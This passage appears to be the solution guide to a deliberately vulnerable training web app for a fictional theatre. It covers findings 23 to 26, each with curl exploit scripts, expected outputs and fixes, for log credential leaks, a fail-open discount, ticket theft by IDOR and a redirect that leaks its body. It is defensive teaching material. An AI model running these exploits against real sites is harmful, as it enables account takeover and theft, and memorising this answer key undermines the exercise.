- **Description:** Each refused sign-in is logged with whatever was typed in the email box. Reset links are logged in full. All staff can read the log.
- **Educational objective:** Read a log for mistakes that people make.
- **Discovery:** Filter the log by sign-ins. One entry reads "Refused Overture-Bassoon-58", 19 seconds before the manager signs in. The manager typed the password in the wrong box.
- **Validation:**

```bash
login $K kofi.mensah@larkspurplayhouse.example Lantern-Gel-L201     # or the account from finding 16
curl -s -b $K "$U/stage-door/log?kind=sign-in" | grep -oE '(Refused Overture|Welcome beatrix)[^<]*'
curl -s -b $K "$U/stage-door/log?kind=post" | grep -oE '/reset/[0-9a-f]{32}' | head -1
```

- **Expected output contains:** `Refused Overture-Bassoon-58`
- **Impact:** Gives the manager's password (use it with finding 18) and working reset links for members.
- **Remediation:** Log an account ID, or "unknown account". Never log links or tokens, and limit who can read the log.

### 24. Friends discount is given when the check fails (CWE-755 (CWE-636))

- **OWASP:** A10:2025 Mishandling of Exceptional Conditions · **Severity:** Medium
- **File:** `Controller/Basket.pm` (`friend_card`, `_known_card`)
- **Endpoint:** `POST /basket/friend-card` (`card`) · **Attack surface:** Anonymous
- **Description:** A letter in the card number breaks the check digit sum. The code catches the error and gives the discount on trust.
- **Educational objective:** Push a check into an error and see which way it falls.
- **Discovery:** A wrong number gives "We can't find that card" and a short one asks for six digits. Keep six characters and make one a letter.
- **Validation:**

```bash
login $K nell.ashby@mail.example Velvet-Row-Seven
FREE=$(curl -s "$U/api/performances/$ID/seats" | tr '{' '\n' | grep '"sold":false' | grep -oP '"seat":"\K\w+' | head -1)
curl -s -o /dev/null -b $K "$U/basket/add" -d "performance=$ID&seats=$FREE"
card(){ curl -s -L -b $K "$U/basket/friend-card" -d "card=$1" | grep -oE "We can[^<]*|Friends price, [^<]*|Total</td><td class=\"num\">[^<]*"; }
card LF-123456
card LF-12345X
```

- **Expected output contains:** `Friends price, 25% off`
- **Impact:** 25% off any order without a Friend card.
- **Remediation:** Refuse the discount when the check cannot be completed. Validate the format first.

### 25. Take a ticket that belongs to another member (CWE-639)

- **OWASP:** A01:2025 Broken Access Control · **Severity:** High
- **File:** `Controller/Account.pm` (`send_ticket`)
- **Endpoint:** `POST /account/tickets/send` (`ticket`) · **Attack surface:** Signed-in member
- **Description:** The ticket is looked up by number with no check that it is yours. Numbers run in order. Reading other orders is blocked, but moving a ticket is not.
- **Educational objective:** Test ownership on actions as well as on pages.
- **Discovery:** Your tickets show their numbers, and "Send to somebody" posts one. Send a number that is not yours to your own address.
- **Validation:**

```bash
curl -s -L -b $J "$U/account/tickets/send" -d ticket=10401 --data-urlencode email=nell.ashby@mail.example | grep -o 'Ticket 10401 for[^<]*'
```

- **Expected output contains:** `has moved from Harriet Quill to Nell Ashby`
- **Impact:** Steals any ticket and shows its holder's name.
- **Remediation:** Require that the ticket belongs to the signed-in member.

### 26. Private page sent along with a redirect (CWE-698 (CWE-285))

- **OWASP:** A01:2025 Broken Access Control · **Severity:** High
- **File:** `Controller/Crew.pm` (`reports`)
- **Endpoint:** `GET /stage-door/reports` · **Attack surface:** Anonymous
- **Description:** The page sets a redirect to sign-in for visitors who are not the manager, then carries on and sends the report in the same reply. A browser follows the redirect and hides it.
- **Educational objective:** Read the body of a redirect. Compare sizes when you scan.
- **Discovery:** Scan `/stage-door/FUZZ` with `common.txt`. Every page answers 302 with size 0, except `reports`, which has a body of several kilobytes.
- **Validation:**

```bash
for p in people log reports; do curl -s -o /dev/null -w "$p %{http_code} %{size_download}\n" "$U/stage-door/$p"; done
curl -s "$U/stage-door/reports" | grep -oE '[a-z.]+@mail.example|combination is <b>[0-9-]*'
```

- **Expected output contains:** `combination is <b>36-07-81`
- **Impact:** Anyone can read sales, the names, emails and phone numbers of the ten best customers, and the safe combination.
- **Remediation:** Stop after the redirect. Put the check in one place before all staff pages.

---

## 7. Discovery paths for unlinked parts

| Part | How it is found |
|---|---|
| `/media/` as JSON, `payroll` | Parent folder of the archive page's own request |
| `/press-room` | Comment in the linked house plan |
| `runtime` section | Error message of `/api/status` |
| Filter names in `/api/performances` | Any extra parameter gives a database error |
| `/stage-door/reports` | `common.txt`, different size from its neighbours |
| `127.0.0.1:7070` | Finding 7, or a port scan through finding 4 |

## 8. Also worth reporting

These are small points outside the 26 findings: the join page behaves differently for an address that already has an account, a password change does not end other sessions, reset links use the `Host` header, and there is no Content Security Policy.

## 9. Looks weak, but is safe

Show search, filter values, `next` on the sign-in page, order pages, the contact form, wrong seals, path tricks under `/media/`, and joining with a company address.
